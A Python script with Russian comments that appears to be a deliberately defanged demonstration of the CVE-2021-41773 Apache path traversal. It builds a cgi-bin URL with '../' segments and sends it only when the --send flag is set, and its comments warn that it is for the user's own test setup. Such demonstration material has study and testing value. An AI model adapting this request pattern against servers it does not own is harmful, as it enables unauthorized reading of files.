import argparse
from urllib.parse import urljoin

try:
    import requests
except ImportError:
    requests = None


def build_poc_url(base_url: str, depth: int, target_file: str) -> str:
    """
    Эмуляция формирования 'подозрительного' URL.
    Здесь НЕ даём готовую боевую строку, а показываем общий принцип.
    """
    base_url = base_url.rstrip("/") + "/"

    # Абстрактный traversal-паттерн (не "боевой"): просто демонстрация идеи
    traversal = "/".join([".."] * depth)

    # Условная уязвимая точка (пример)
    path = f"cgi-bin/{traversal}/{target_file}".replace("//", "/")
    return urljoin(base_url, path)


def main():
    parser = argparse.ArgumentParser(
        description="PoC-эмуляция для CVE-2021-41773 (Apache 2.4.49). По умолчанию НЕ отправляет запрос."
    )
    parser.add_argument("--base-url", default="http://example.com/", help="Базовый URL (пример: http://host:port/)")
    parser.add_argument("--depth", type=int, default=4, help="Глубина выхода по каталогам (для демонстрации)")
    parser.add_argument("--target-file", default="test.txt", help="Какой файл 'пытаемся' запросить (демо)")
    parser.add_argument("--send", action="store_true", help="Отправить запрос (ТОЛЬКО в своём тестовом окружении!)")

    args = parser.parse_args()

    poc_url = build_poc_url(args.base_url, args.depth, args.target_file)

    print("[*] CVE-2021-41773 PoC (эмуляция)")
    print("[*] Сформированный URL (демонстрация):")
    print("    ", poc_url)
    print("[*] Потенциальная атака: попытка path traversal через специально сформированный путь.")

    if not args.send:
        print("[!] Режим эмуляции: запрос НЕ отправлялся. Добавь --send, если тестируешь СВОЙ стенд.")
        return

    if requests is None:
        print("[-] Не установлен requests. Установи: pip install requests")
        return

    print("[*] Отправляю GET (только для тестового стенда)...")
    try:
        r = requests.get(poc_url, timeout=10)
        print("[*] Код ответа:", r.status_code)
        print("[*] Первые 200 символов ответа:")
        print(r.text[:200])
        if r.status_code == 200 and r.text:
            print("[+] Потенциально похоже на успешный ответ (не является строгим подтверждением уязвимости).")
        else:
            print("[-] Признаков успеха не видно (или стенд не уязвим).")
    except Exception as e:
        print("[-] Ошибка при запросе:", e)


if __name__ == "__main__":
    main()
